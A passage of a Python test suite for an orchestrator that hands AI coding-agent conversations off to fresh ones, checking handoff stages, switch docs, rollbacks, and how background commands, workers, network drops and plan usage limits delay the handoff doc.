        self.assertIsNone(self.owner.record.get("demo")["handoff"])
        self.report(190000)
        self.assertEqual(self.owner.record.get("demo")["handoff"]["tries"], 0)          # due anew
        self.owner.record.update("demo", handoff={"stage": "written", "since": 1, "doc": "/x.md", "tries": 1})
        self.report(1000)
        self.assertEqual(self.owner.record.get("demo")["handoff"]["stage"], "written")

    def test_the_steps_that_wait_for_a_safe_moment_and_a_raised_threshold_leaves_the_later_ones(self):
        self.report(150000)
        self.assertEqual(self.mine._handoff_step(), "due")
        for stage in ("written", "fresh due"):
            self.owner.record.update("demo", handoff={"stage": stage, "since": 1, "doc": "/x.md", "tries": 1})
            self.assertEqual(self.mine._handoff_step(), stage)
            self.owner.handoff_percent = 80             # the threshold raised mid-handoff: left to its steps
            self.mine.rejudge()
            self.report(1000)                           # and so is a compaction
            self.assertEqual(self.mine._handoff_step(), stage)
            self.owner.handoff_percent = agent_names.HANDOFF_DEFAULT
        self.owner.record.update("demo", handoff={"stage": "writing", "since": 1, "doc": None, "tries": 1})
        self.assertIsNone(self.mine._handoff_step())
        # a handoff an earlier operator left (after three tries) is due again, with its tries, at the next look
        self.owner.record.update("demo", handoff={"stage": "left", "since": 1, "doc": None, "tries": 3},
                                 usage={"used": 150000, "size": 200000})
        self.assertEqual(self.mine._handoff_step(), "due")
        marks = self.owner.record.get("demo")["handoff"]
        self.assertEqual((marks["stage"], marks["tries"]), ("due", 3))
        self.owner.record.update("demo", handoff={"stage": "written", "since": 1, "doc": "/x.md", "tries": 1})
        self.mine._pending = {"session": "s2", "handoff": None}     # a new conversation that has not answered
        self.assertIsNone(self.mine._handoff_step())

    # -- the marks of a switch doc
    def asks(self, agent):
        """The agent model setting now asks for agent."""
        self.owner.setting, self.owner.wanted = "a-setting", lambda setting=None: (agent, None)

    def switch_marks(self, **more):
        marks = {"stage": "written", "since": 1, "doc": str(self.root / "doc.md"), "tries": 1, "switch": "codex",
                 **more}
        self.owner.record.update("demo", handoff=marks)
        return marks

    def test_a_kept_switch_doc_waits_for_its_end_while_the_setting_asks_for_its_agent(self):
        self.asks("codex")
        marks = self.switch_marks()
        self.report(1000)
        self.assertEqual(self.mine._handoff_step(), "written")
        self.assertEqual(self.owner.record.get("demo")["handoff"], marks)
        # a doc with no switch in its marks is a threshold doc, whatever the setting asks
        self.asks("claude")
        self.owner.record.update("demo", handoff={"stage": "written", "since": 1, "doc": "/x.md", "tries": 1})
        self.assertEqual(self.mine._handoff_step(), "written")
        self.assertEqual(self.owner.notes, [])

    def test_a_kept_switch_doc_is_cleared_once_the_setting_no_longer_asks_for_its_agent(self):
        self.asks("claude")
        self.report(1000)
        self.switch_marks()
        with mock.patch.object(lanes, "now", lambda: LATER):
            self.assertIsNone(self.mine._handoff_step())
        self.assertIsNone(self.owner.record.get("demo")["handoff"])
        self.assertEqual(self.owner.notes, ["the switch doc of lane demo is not used: the agent model setting no longer "
                                            "asks for codex, so the conversation goes on and its doc stays in the "
                                            "handoffs folder"])
        self.assertIsNone(self.mine._handoff_step())            # said once, and nothing waits any more
        self.assertEqual(len(self.owner.notes), 1)

    def test_a_cleared_switch_doc_leaves_a_conversation_at_the_threshold_due(self):
        self.asks("claude")
        self.report(150000)
        self.switch_marks(tries=2)
        with mock.patch.object(lanes, "now", lambda: LATER):
            self.assertEqual(self.mine._handoff_step(), "due")
        self.assertEqual(self.owner.record.get("demo")["handoff"],
                         {"stage": "due", "since": LATER, "doc": None, "tries": 2})

    def test_a_kept_switch_doc_is_left_alone_when_no_setting_has_been_heard(self):
        self.owner.setting = None
        self.owner.wanted = lambda setting=None: ("claude", None)
        marks = self.switch_marks()
        self.assertEqual(self.mine._handoff_step(), "written")
        self.assertEqual(self.owner.record.get("demo")["handoff"], marks)

    def test_a_switch_doc_turn_that_rolls_back_puts_the_handoff_back_as_it_was_and_removes_the_read_back_file(self):
        for before in (None, {"stage": "due", "since": 5, "doc": None, "tries": 2}):
            with self.subTest(before=before):
                inside = Path(self.mine.handoffs) / "conversation-demo-20261106-221351.txt"
                inside.write_text("the whole conversation")
                outside = self.root / "conversation-elsewhere.txt"
                outside.write_text("not in the handoffs folder")
                self.owner.notes.clear()
                self.owner.record.update("demo", handoff={"stage": "writing", "since": 7, "doc": "/x.md", "tries": 1,
                                                          "switch": "codex", "before": before, "by": "codex",
                                                          "read_back": str(inside)})
                self.mine._handoff_back(7, 1, "its turn did not end")
                self.assertEqual(self.owner.record.get("demo")["handoff"], before)
                self.assertEqual(self.owner.notes, ["the switch doc of lane demo was not written (its turn did not "
                                                    "end); the handoff is back as it was"])
                self.assertFalse(inside.exists())
                self.assertTrue(outside.exists())
                self.owner.record.update("demo", handoff={"stage": "writing", "since": 7, "doc": "/x.md", "tries": 1,
                                                          "switch": "codex", "before": before,
                                                          "read_back": str(outside)})
                self.mine._handoff_back(7, 1, "again")
                self.assertTrue(outside.exists())               # never one outside the lane's handoffs folder

    def test_a_threshold_handoff_that_rolls_back_still_goes_back_to_due_with_the_try_counted(self):
        # guard: only a handoff whose marks carry switch goes back as it was
        self.owner.record.update("demo", handoff={"stage": "writing", "since": 7, "doc": "/x.md", "tries": 2})
        self.mine._handoff_back(7, 2, "its file is empty")
        self.assertEqual(self.owner.record.get("demo")["handoff"], {"stage": "due", "since": 7, "doc": None, "tries": 2})

    def test_a_record_left_writing_for_a_switch_goes_back_as_it_was_when_the_conversation_is_picked_up(self):
        before = {"stage": "due", "since": 5, "doc": None, "tries": 2}
        self.owner.record.update("demo", handoff={"stage": "writing", "since": 7, "doc": "/x.md", "tries": 1,
                                                  "switch": "codex", "before": before})
        self.mine._writing_lost()
        self.assertEqual(self.owner.record.get("demo")["handoff"], before)
        self.owner.record.update("demo", handoff={"stage": "writing", "since": 7, "doc": "/x.md", "tries": 3})
        self.mine._writing_lost()           # guard: a threshold handoff goes back to due with the try counted
        self.assertEqual(self.owner.record.get("demo")["handoff"], {"stage": "due", "since": 7, "doc": None, "tries": 3})


# -- everything up to the doc being asked for: background work, workers that were told, holds that only time lifts -----

AGAIN = getattr(lanes, "HANDOFF_AGAIN", 60)     # seconds before a held moment is looked for again by time

NETWORK_DOWN = acp.AcpError(
    "the agent refused the request: Internal error: API Error: Can't reach the API server — check your internet "
    "or DNS (ENOTFOUND)", code=acp.INTERNAL_ERROR,
    said="Internal error: API Error: Can't reach the API server — check your internet or DNS (ENOTFOUND)")


class TurnClient(DetailClient):
    """A DetailClient that takes the operator's own turns: each text sent is kept in sent, and the turn ends as errors
    say (a list, one for each turn sent: an error the agent answers with, or None for a turn that ends well). A turn
    that asks for the handoff doc writes it at the path the message names."""

    def __init__(self):
        super().__init__()
        self.sent, self.tasks, self.errors = [], [], []
        self.background_subagents = True

    def own_tasks(self, workers=True):
        return [one for one in self.tasks if workers or not one.get("worker")]

    def start_prompt(self, text, tag=None):
        self.sent.append(text)
        error = self.errors.pop(0) if self.errors else None
        turn = acp.Turn(tag)
        turn.error, turn.stop_reason = error, "end_turn"
        if error is None and ASKED in text:
            path = re.search(r"^(/\S+\.md)$", text, re.M).group(1)
            Path(path).write_text(DOC)
        turn.done.set()
        return turn

    def cancel(self):
        pass


class BeforeTheDoc(MomentCase):
    """What a due handoff does before it asks for the doc, with the clock moved and the agent's client scripted
    (TurnClient): it tells the agent of the background commands that hold its safe moment, asks again of the workers
    that ignore the stop or start after it, sends again what a dropped network refused, and looks for its moment
    again when only time lifts what held it back (the plan's limit mark, a dropped network)."""

    def setUp(self):
        super().setUp()
        self.wall, self.mono = [LATER], [5000.0]
        for patch in (mock.patch.object(lanes, "now", lambda: self.wall[0]),
                      mock.patch.object(acp, "clock", lambda: self.mono[0]),
                      mock.patch.object(lanes, "HANDOFF_GOES_AHEAD", True)):
            patch.start()
            self.addCleanup(patch.stop)

        def hand_off(mine):
            self.owner.calls.append(mine._off_now)
            mine.write_handoff()
            return False

        self.owner.hand_off = hand_off
        self.owner.list_doc = lambda lane, path: None
        self.mine.client = self.client = TurnClient()

    def tick(self, seconds):
        self.wall[0] += seconds
        self.mono[0] += seconds

    def command(self, ident="bx7", name="tail -F build.log"):
        return {"id": ident, "call": "toolu_" + ident, "tag": None, "name": name, "worker": None}

    def stage(self):
        return (self.owner.record.get("demo") or {}).get("handoff") or {}

    def winding(self, notes, **more):
        self.report(150000)
        self.owner.record.update("demo", handoff={**self.stage(), "stage": "winding", "wound": int(self.wall[0]),
                                                  "late": False, "notes": notes, **more})

    def note(self, key, name, told, path=None):
        return {"key": key, "card": "m1", "name": name, "path": str(path or self.root / ("note-%s.md" % key)),
                "told": told}

    def run_worker(self, key, name):
        self.mine._workers[key] = {"name": name, "tag": None, "id": "id-" + key}

    # -- the agent's own background work holds the moment: it is told what runs, once, and again if it still does
    def test_a_background_command_that_holds_the_safe_moment_is_told_to_the_agent_and_told_again_to_stop_now(self):
        self.report(150000)
        self.client.tasks = [self.command()]
        self.client.work = [{"pid": 4242, "parent": 4200, "parent_command": "/bin/zsh -c source snapshot.sh",
                             "started": self.wall[0] - 300, "command": "tail -n +1 -F build.log"}]
        # seen running: not told at once, for what ends at once costs no message
        self.assertEqual(self.mine._listen_wait(), (lanes.HANDOFF_LISTEN, False, True))
        self.tick(lanes.HANDOFF_BLOCK_GAP)
        self.assertEqual(self.mine._listen_wait(), (0, True, True))      # it still runs: the moment is taken to tell it
        self.assertTrue(self.mine._moment())
        self.assertEqual(self.owner.calls, [], "the doc is not asked for while it runs")
        self.assertEqual(len(self.client.sent), 1)
        told = self.client.sent[0]
        self.assertIn("This message is from Facilitator's operator, not from a card.", told)
        self.assertIn('"tail -F build.log" (a background command or monitor of yours, task ID bx7)', told)
        self.assertIn("- process 4242, started", told)
        self.assertIn("tail -n +1 -F build.log", told)
        self.assertIn("One you expect to end within 10 minutes: let it run.", told)
        self.assertIn("The handoff doc is asked for once none of it runs", told)
        self.assertEqual(self.stage()["stage"], "due")      # nothing is paused: a compaction ends it as before
        self.assertTrue([n for n in self.owner.notes if "background command(s) or process(es) to a close" in n])
        # told once: the lane goes on taking cards, and nothing more is sent within the 10 minutes
        for _ in range(3):
            self.tick(lanes.HANDOFF_BLOCK_GAP)
            self.assertEqual(self.mine._listen_wait(), (lanes.HANDOFF_LISTEN, False, True))
        self.assertEqual(len(self.client.sent), 1)
        # still running 10 minutes after it was told: told again, to stop now
        self.tick(lanes.HANDOFF_FINISH)
        self.assertEqual(self.mine._listen_wait(), (0, True, True))
        self.assertTrue(self.mine._moment())
        self.assertEqual(len(self.client.sent), 2)
        self.assertIn("These were given 10 minutes to end and are still running. Stop each one now", self.client.sent[1])
        # and every 10 minutes after that, as often as it takes, with when it was asked, the agent seeing to each
        self.tick(lanes.HANDOFF_FINISH)
        self.assertEqual(self.mine._listen_wait(), (0, True, True))
        self.assertTrue(self.mine._moment())
        self.assertEqual(len(self.client.sent), 3)
        self.assertIn("These were asked to stop 10 minutes ago and are still running, so the handoff doc still waits "
                      "for them. Check on each one", self.client.sent[2])
        self.assertNotIn("Stop each one now", self.client.sent[2])
        # once it ends, the doc is asked for at the next safe moment
        self.client.tasks, self.client.work = [], []
        self.tick(lanes.HANDOFF_BLOCK_GAP)
        self.assertEqual(self.mine._listen_wait(), (0, True, True))
        self.assertTrue(self.mine._moment())
        self.assertEqual(self.owner.calls, [True])
        self.assertEqual(self.stage()["stage"], "written")

    def test_background_work_that_ends_by_itself_within_a_minute_costs_no_message(self):
        self.report(150000)
        self.client.tasks = [self.command()]
        self.assertEqual(self.mine._listen_wait(), (lanes.HANDOFF_LISTEN, False, True))
        self.tick(lanes.HANDOFF_BLOCK_GAP - 1)
        self.client.tasks = []
        self.assertEqual(self.mine._listen_wait(), (0, True, True))     # the moment, for the doc
        self.assertEqual(self.client.sent, [])

    def test_work_that_is_a_workers_or_a_turns_or_held_by_the_plan_limit_is_not_told_as_background_work(self):
        self.report(150000)
        self.client.tasks = [self.command()]
        self.assertEqual(self.mine._listen_wait()[:2], (lanes.HANDOFF_LISTEN, False))
        self.tick(lanes.HANDOFF_BLOCK_GAP)
        self.run_worker("k1", "alpha")      # a worker runs: it is brought to a close first, as it is while a command runs
        self.assertEqual(self.mine._listen_wait()[:2], (0, True))
        self.assertTrue(self.mine._moment())
        self.assertEqual(len(self.client.sent), 1)
        self.assertIn("These workers are still running", self.client.sent[0])
        self.assertNotIn("task ID bx7", self.client.sent[0])
        self.client.sent.clear()
        self.mine._workers.clear()
        self.client.turns = 1               # a turn is open: nothing is told, as before
        self.tick(lanes.HANDOFF_BLOCK_GAP)
        self.assertEqual(self.mine._listen_wait()[:2], (lanes.HANDOFF_LISTEN, False))
        self.client.turns = 0
        self.tick(lanes.HANDOFF_BLOCK_GAP)
        self.assertEqual(self.mine._listen_wait(), (0, True, True))
        with mock.patch.object(lanes, "HANDOFF_GOES_AHEAD", False):     # a handoff that does not go ahead says nothing
            self.assertEqual(self.mine._listen_wait()[:2], (lanes.WAIT_SECONDS, False))
        self.assertEqual(self.client.sent, [])

    def test_a_message_about_background_work_the_agent_refused_is_sent_again_when_the_network_is_back(self):
        self.report(150000)
        self.client.tasks = [self.command()]
        self.client.errors = [NETWORK_DOWN]
        self.mine.table = {"fake": {"group_check": True, "limit_error": "claude", "server": ("127.0.0.1", 9)}}
        up = [False]
        with mock.patch.object(lanes, "reachable", lambda server: up[0]):
            self.mine._listen_wait()
            self.tick(lanes.HANDOFF_BLOCK_GAP)
            self.assertEqual(self.mine._listen_wait(), (0, True, True))
            self.assertTrue(self.mine._moment())
            self.assertEqual(len(self.client.sent), 1)      # refused: it told the agent nothing
            self.assertTrue([n for n in self.owner.notes if "refused the turn that brings its background work" in n])
            self.tick(AGAIN)
            self.assertEqual(self.mine._listen_wait()[:2], (lanes.HANDOFF_LISTEN, False))     # the network is down
            up[0] = True
            self.tick(AGAIN)
            self.assertEqual(self.mine._listen_wait(), (0, True, True))
            self.assertTrue(self.mine._moment())
            self.assertEqual(len(self.client.sent), 2)
            self.assertEqual(self.client.sent[1], self.client.sent[0])

    # -- workers told to stop: one that ignores it, or starts after it, is asked again
    def test_a_worker_that_started_after_the_others_were_told_is_told_at_once_and_the_others_are_not_told_again(self):
        self.winding([self.note("k1", "alpha", int(self.wall[0]) - 30)], late=False)
        self.run_worker("k1", "alpha")
        self.run_worker("k2", "beta")
        self.assertTrue(self.mine._winding_late())      # a worker with no note: its message is owed
        self.assertEqual(self.mine._listen_wait(), (0, True, True))
        self.assertTrue(self.mine._moment())
        self.assertEqual(len(self.client.sent), 1)
        told = self.client.sent[0]
        self.assertIn("- beta, started for card", told)
        self.assertNotIn("- alpha,", told)
        self.assertIn("A worker you expect to finish within 10 minutes: let it run.", told)
        notes = {one["key"]: one for one in self.stage()["notes"]}
        self.assertEqual(notes["k2"]["told"], int(self.wall[0]))
        self.assertEqual(notes["k1"]["told"], int(self.wall[0]) - 30)
        self.assertFalse(self.mine._winding_late())
        # and the log says what the doc waits for
        self.tick(lanes.HANDOFF_BLOCK_GAP)
        self.mine._listen_wait()
        said = [n for n in self.owner.notes if "workers_told_to_stop" in n]
        self.assertTrue(said, self.owner.notes[-3:])
        self.assertIn("alpha", said[-1])
        self.assertIn("beta", said[-1])

    def test_a_worker_that_ignores_the_stop_now_message_is_told_again_every_ten_minutes(self):
        self.winding([self.note("k1", "alpha", int(self.wall[0]) - lanes.HANDOFF_FINISH - 5)], late=True)
        self.run_worker("k1", "alpha")
        for round_ in range(1, 4):
            self.assertTrue(self.mine._winding_late(), round_)
            self.assertEqual(self.mine._listen_wait(), (0, True, True))
            self.assertTrue(self.mine._moment())
            self.assertEqual(len(self.client.sent), round_)
            if round_ == 1:
                self.assertIn("These workers were given 10 minutes to finish and are still running. Stop each one "
                              "now", self.client.sent[-1])
            else:
                # asked to stop before: the facts, with when, and the agent checks on each, since one may be at
                # just what it was asked, its commit or its note
                self.assertIn("These workers were asked to stop 10 minutes ago and are still running, so the handoff "
                              "doc still waits for them. Check on each one: one still committing its work or writing "
                              "its note", self.client.sent[-1])
                self.assertNotIn("Stop each one now", self.client.sent[-1])
            self.assertIn("- alpha, started for card m1: note to %s" % (self.root / "note-k1.md"), self.client.sent[-1])
            self.assertFalse(self.mine._winding_late())
            self.tick(lanes.HANDOFF_FINISH - 1)
            self.assertFalse(self.mine._winding_late())
            self.tick(1)

    def test_workers_told_late_and_workers_not_told_yet_get_their_own_messages_one_after_the_other(self):
        self.winding([self.note("k1", "alpha", int(self.wall[0]) - lanes.HANDOFF_FINISH - 5)], late=False)
        self.run_worker("k1", "alpha")
        self.run_worker("k2", "beta")
        self.assertTrue(self.mine._moment())
        self.assertEqual(len(self.client.sent), 1)
        self.assertIn("Stop each one now", self.client.sent[0])
        self.assertIn("- alpha,", self.client.sent[0])
        self.assertNotIn("- beta,", self.client.sent[0])
        self.assertEqual(self.mine._listen_wait(), (0, True, True))     # beta is told next, at once
        self.assertTrue(self.mine._moment())
        self.assertEqual(len(self.client.sent), 2)
        self.assertIn("- beta,", self.client.sent[1])
        self.assertIn("A worker you expect to finish within 10 minutes", self.client.sent[1])

    def test_the_log_says_what_the_doc_waits_for_as_any_block_not_at_every_listen_call(self):
        # while workers wind down the listen calls come every HANDOFF_LISTEN seconds: the line is said when it
        # changes, and the same line again only every HANDOFF_BLOCK_EVERY (the log keeps 256 KB)
        self.winding([self.note("k1", "alpha", int(self.wall[0]) - 30)], late=False)
        self.run_worker("k1", "alpha")
        self.mine._looked = True        # the moment was taken for them: they were told
        for _ in range(10):
            self.assertEqual(self.mine._listen_wait(), (lanes.HANDOFF_LISTEN, False, True))
            self.tick(lanes.HANDOFF_LISTEN)
        said = [n for n in self.owner.notes if "workers_told_to_stop" in n]
        self.assertEqual(len(said), 1, said)
        self.run_worker("k2", "beta")       # a change is said at the next look
        self.mine._looked = True
        self.mine._say_what_blocks("due", self.mine._winding_blocks)
        self.tick(lanes.HANDOFF_BLOCK_GAP)
        self.mine._say_what_blocks("due", self.mine._winding_blocks)
        said = [n for n in self.owner.notes if "workers_told_to_stop" in n]
        self.assertEqual(len(said), 2, said)
        self.assertIn("beta, not told yet", said[-1])

    def test_a_later_run_of_a_worker_that_was_told_is_the_same_worker_and_is_not_told_as_a_new_one(self):
        # the agent stops a worker that waits on its own background work, or has one write its note, with
        # SendMessage: Claude Code tells that run by a call of its own, so a key of its own, with the worker's ID
        self.report(150000)
        self.run_worker("k1", "alpha")
        self.assertEqual(self.mine._listen_wait(), (0, True, True))
        self.assertTrue(self.mine._moment())
        self.assertEqual(len(self.client.sent), 1)
        path = self.stage()["notes"][0]["path"]
        self.assertEqual(self.stage()["notes"][0]["id"], "id-k1")
        del self.mine._workers["k1"]
        self.mine._workers["toolu_send"] = {"name": "alpha", "tag": None, "id": "id-k1"}
        self.assertFalse(self.mine._winding_late())
        self.tick(lanes.HANDOFF_BLOCK_GAP)
        self.assertEqual(self.mine._listen_wait(), (lanes.HANDOFF_LISTEN, False, True))
        self.assertTrue(self.mine._moment())
        self.assertEqual(len(self.client.sent), 1, "no message about a new worker, with a note file of its own")
        self.assertEqual(len(self.stage()["notes"]), 1)
        # its time counts from when the worker was told, and the stop now names the same note
        self.tick(lanes.HANDOFF_FINISH)
        self.assertTrue(self.mine._winding_late())
        self.assertEqual(self.mine._listen_wait(), (0, True, True))
        self.assertTrue(self.mine._moment())
        self.assertEqual(len(self.client.sent), 2)
        self.assertIn("Stop each one now", self.client.sent[1])
        self.assertIn("- alpha, started for card", self.client.sent[1])
        self.assertIn("note to %s" % path, self.client.sent[1])

    def test_a_later_run_of_a_told_worker_stopped_before_its_note_is_named_as_stopped(self):
        # the run that takes a paused worker's place, or one SendMessage carries on, has a key of its own and the
        # worker's ID: stopped before it wrote its note, its note entry was not found by that key, so the doc
        # message and the wake left the worker out
        self.report(150000)
        self.run_worker("k1", "alpha")
        self.assertEqual(self.mine._listen_wait(), (0, True, True))
        self.assertTrue(self.mine._moment())
        del self.mine._workers["k1"]
        self.mine._workers["toolu_send"] = {"name": "alpha", "tag": None, "id": "id-k1"}
        self.mine._worker_ended("toolu_send", {"name": "alpha", "tag": None, "task": "id-k1", "run": None,
                                               "id": "id-k1", "call": None}, "stopped")
        notes = lanes._notes(self.stage())
        self.assertEqual([(one["key"], one.get("stopped")) for one in notes], [("k1", True)])
        self.assertEqual([(name, path) for name, _, path in lanes._note_list(notes)], [("alpha", None)])

    def test_processes_a_told_background_command_starts_later_cost_no_message_of_their_own(self):
        # a test run in the background starts a process for each file: each is that command's, told with it
        self.report(150000)
        shell = {"pid": 4242, "parent": 4200, "parent_command": "claude", "started": self.wall[0] - 30,
                 "command": "/bin/zsh -c npm test"}
        self.client.work = [shell]
        self.mine._listen_wait()
        self.tick(lanes.HANDOFF_BLOCK_GAP)
        self.assertEqual(self.mine._listen_wait(), (0, True, True))
        self.assertTrue(self.mine._moment())
        self.assertEqual(len(self.client.sent), 1)
        for pid in (4300, 4301, 4302):
            self.client.work = [shell, {"pid": pid, "parent": 4242, "parent_command": "/bin/zsh -c npm test",
                                        "started": self.wall[0], "command": "node --test file-%d.test.cts" % pid}]
            for _ in range(2):
                self.tick(lanes.HANDOFF_BLOCK_GAP)
                self.assertEqual(self.mine._listen_wait()[:2], (lanes.HANDOFF_LISTEN, False))
        self.assertEqual(len(self.client.sent), 1)
        # a process of a branch of its own is told of as it is
        self.client.work = [shell, {"pid": 5000, "parent": 4200, "parent_command": "claude", "started": self.wall[0],
                                    "command": "sleep 1700"}]
        self.tick(lanes.HANDOFF_BLOCK_GAP)
        self.assertEqual(self.mine._listen_wait()[:2], (lanes.HANDOFF_LISTEN, False))     # seen: not told at once
        self.tick(lanes.HANDOFF_BLOCK_GAP)
        self.assertEqual(self.mine._listen_wait(), (0, True, True))
        self.assertTrue(self.mine._moment())
        self.assertEqual(len(self.client.sent), 2)
        self.assertIn("- process 5000, started", self.client.sent[1])
        self.assertNotIn("- process 4242,", self.client.sent[1])

    def test_a_record_an_earlier_operator_left_with_no_told_counts_its_workers_told_when_they_were_wound(self):
        notes = [{"key": "k1", "card": "m1", "name": "alpha", "path": str(self.root / "n1.md")}]
        self.winding(notes, late=False, wound=int(self.wall[0]) - 60)
        self.run_worker("k1", "alpha")
        self.assertFalse(self.mine._winding_late())
        self.tick(lanes.HANDOFF_FINISH)
        self.assertTrue(self.mine._winding_late())

    # -- the message to the workers is refused (a dropped network, a Mac that slept): it is sent again
    def test_a_stop_message_the_agent_refused_is_sent_again_when_the_network_is_back_not_ten_minutes_after(self):
        self.mine.table = {"fake": {"group_check": True, "limit_error": "claude", "server": ("127.0.0.1", 9)}}
        self.client.errors = [NETWORK_DOWN]
        self.report(150000)
        self.run_worker("k1", "alpha")
        up = [False]
        with mock.patch.object(lanes, "reachable", lambda server: up[0]):
            self.assertEqual(self.mine._listen_wait(), (0, True, True))
            self.assertTrue(self.mine._moment())
            self.assertEqual(len(self.client.sent), 1)
            self.assertTrue([n for n in self.owner.notes if "refused the turn that brings its workers" in n])
            self.assertTrue(self.mine._winding_late(), "it told the agent nothing, so the message is still owed")
            self.tick(AGAIN)
            self.assertEqual(self.mine._listen_wait()[:2], (lanes.HANDOFF_LISTEN, False))     # the network is down
            self.assertEqual(len(self.client.sent), 1)
            up[0] = True
            self.tick(AGAIN)
            self.assertEqual(self.mine._listen_wait(), (0, True, True))
            self.assertTrue(self.mine._moment())
        self.assertEqual(len(self.client.sent), 2)
        again = self.client.sent[1]
        self.assertIn("A worker you expect to finish within 10 minutes: let it run.", again)
        self.assertNotIn("Stop each one now", again)
        self.assertFalse(self.mine._winding_late())

    def test_a_stop_now_message_the_agent_refused_is_sent_again_as_stop_now(self):
        self.mine.table = {"fake": {"group_check": True, "limit_error": "claude", "server": ("127.0.0.1", 9)}}
        self.winding([self.note("k1", "alpha", int(self.wall[0]) - lanes.HANDOFF_FINISH - 5)], late=False)
        self.run_worker("k1", "alpha")
        self.client.errors = [NETWORK_DOWN]
        with mock.patch.object(lanes, "reachable", lambda server: True):
            self.assertTrue(self.mine._moment())
            self.assertEqual(len(self.client.sent), 1)
            self.assertTrue(self.mine._winding_late())
            self.tick(AGAIN)
            self.assertEqual(self.mine._listen_wait(), (0, True, True))
            self.assertTrue(self.mine._moment())
        self.assertEqual(len(self.client.sent), 2)
        self.assertIn("Stop each one now", self.client.sent[1])

    # -- the plan's limit mark held the doc back: only time lifts it, so it is looked for again
    def claude_lane(self, windows, **entry):
        limits = self.root / "claude-limits.json"
        limits.write_text(json.dumps(windows))
        self.owner.limits_file = str(limits)
        claude = lanes.Orchestrator(self.owner, "demo", "claude", "demo-opus-20261110_000000Z", "",
                                    str(self.project), "demo")
        claude.handoffs = self.mine.handoffs
        claude.client = self.client
        claude.table = {"claude": {"group_check": True, "limit_error": "claude", **entry}}
        claude._listening = claude._handed_one = True
        claude._usage({"sessionUpdate": "usage_update", "used": 150000, "size": 200000})
        return claude, limits

    def test_a_doc_held_back_by_the_plans_limit_is_asked_for_when_the_window_resets_with_no_card(self):
        claude, limits = self.claude_lane({"seven_day": {"used_percentage": 99, "resets_at": self.wall[0] + 600}})
        self.assertEqual(claude._listen_wait(), (0, True, True))
        self.assertTrue(claude._moment())
        self.assertEqual(self.client.sent, [])
        self.assertEqual(self.stage()["stage"], "due")
        # nothing of the agent runs and the usage file changes only while an agent works: it is read again by time,
        # the listen call ending when that is due
        self.assertEqual(claude._listen_wait(), (AGAIN + 1, False, True))
        self.tick(AGAIN)
        self.assertEqual(claude._listen_wait()[:2], (0, True))      # still at 99 percent: looked at, held again
        self.assertTrue(claude._moment())
        self.assertEqual(self.client.sent, [])
        self.tick(600)                                              # the window's reset time passed
        self.assertEqual(claude._listen_wait(), (0, True, True))
        self.assertTrue(claude._moment())
        self.assertEqual(len(self.client.sent), 1)
        self.assertIn(ASKED, self.client.sent[0])
        self.assertEqual(self.stage()["stage"], "written")
        self.assertEqual(len([n for n in self.owner.notes if "did not start" in n]), 1)     # said once

    def test_a_doc_held_back_by_the_plans_limit_is_asked_for_when_a_lower_usage_is_written_with_no_card(self):
        claude, limits = self.claude_lane({"five_hour": {"used_percentage": 99, "resets_at": self.wall[0] + 7200}})
        self.assertTrue(claude._moment())
        self.assertEqual(self.client.sent, [])
        limits.write_text(json.dumps({"five_hour": {"used_percentage": 3, "resets_at": self.wall[0] + 7200}}))
        self.tick(AGAIN)
        self.assertEqual(claude._listen_wait(), (0, True, True))
        self.assertTrue(claude._moment())
        self.assertEqual(len(self.client.sent), 1)

    # -- the doc turn was cut off by a dropped network: it is asked for again when the network is back
    def test_a_doc_turn_a_dropped_network_cut_off_is_asked_for_again_when_the_network_is_back_with_no_card(self):
        claude, _ = self.claude_lane({}, server=("127.0.0.1", 9))
        self.client.errors = [NETWORK_DOWN]
        up = [False]
        with mock.patch.object(lanes, "reachable", lambda server: up[0]):
            self.assertEqual(claude._listen_wait(), (0, True, True))
            self.assertTrue(claude._moment())
            self.assertEqual(len(self.client.sent), 1)
            self.assertEqual(self.stage(), {"stage": "due", "since": LATER, "doc": None, "tries": 1})
            for _ in range(3):      # while the network is down it is not tried, and the lane takes its cards
                self.tick(AGAIN)
                self.assertEqual(claude._listen_wait()[:2], (AGAIN + 1, False))
            self.assertEqual(len(self.client.sent), 1)
            up[0] = True
            self.tick(AGAIN)
            self.assertEqual(claude._listen_wait(), (0, True, True))
            self.assertTrue(claude._moment())
        self.assertEqual(len(self.client.sent), 2)
        self.assertEqual(self.stage()["stage"], "written")
        self.assertEqual(self.stage()["tries"], 2)

    def test_a_doc_turn_refused_for_any_other_reason_is_not_looked_for_again_until_something_ran(self):
        claude, _ = self.claude_lane({})
        self.client.errors = [acp.AcpError("the agent refused the request: Internal error: something broke",
                                           code=acp.INTERNAL_ERROR, said="Internal error: something broke")]
        self.assertTrue(claude._moment())
        self.assertEqual(len(self.client.sent), 1)
        self.tick(5 * AGAIN)
        self.assertEqual(claude._listen_wait(), (lanes.WAIT_SECONDS, False, True))
        self.assertEqual(len(self.client.sent), 1)

    # -- the doc is kept and background work still holds the end of the conversation: it is told as at the due step
    def test_background_work_that_holds_the_end_of_a_conversation_for_its_kept_doc_is_told_to_the_agent_in_words_for_a_kept_doc(self):
        doc = self.root / "doc.md"
        doc.write_text(DOC)
        self.report(150000)
        self.owner.record.update("demo", handoff={"stage": "written", "since": int(self.wall[0]), "doc": str(doc),
                                                  "tries": 1})
        self.client.tasks = [self.command()]
        # seen running: not told at once, for what ends at once costs no message
        self.assertEqual(self.mine._listen_wait(), (lanes.HANDOFF_LISTEN, False, True))
        self.tick(lanes.HANDOFF_BLOCK_GAP)
        self.assertEqual(self.mine._listen_wait(), (0, True, True))      # it still runs: the moment is taken to tell it
        self.assertTrue(self.mine._moment())
        self.assertEqual(self.owner.calls, [], "the conversation does not end while it runs")
        self.assertEqual(len(self.client.sent), 1)
        told = self.client.sent[0]
        self.assertIn("This conversation's handoff doc is written", told)
        self.assertIn('"tail -F build.log" (a background command or monitor of yours, task ID bx7)', told)
        self.assertIn("This conversation ends for the new one once none of it runs", told)
        self.assertIn("One you expect to end within 10 minutes: let it run.", told)
        self.assertNotIn("The handoff doc is asked for once", told)     # the doc is written already
        self.assertNotIn("for the handoff doc", told)
        self.assertEqual(self.stage()["stage"], "written")      # nothing goes back to due for it
        self.assertTrue([n for n in self.owner.notes if "to a close before its handoff (its doc is kept)" in n])
        # still running 10 minutes later: told again, to stop now, in the same words
        self.tick(lanes.HANDOFF_FINISH)
        self.assertEqual(self.mine._listen_wait(), (0, True, True))
        self.assertTrue(self.mine._moment())
        self.assertIn("Stop each one now", self.client.sent[1])
        self.assertIn("This conversation's handoff doc is written", self.client.sent[1])
        # once it ends, the conversation ends for its doc at the next safe moment
        self.client.tasks = []
        self.tick(lanes.HANDOFF_BLOCK_GAP)
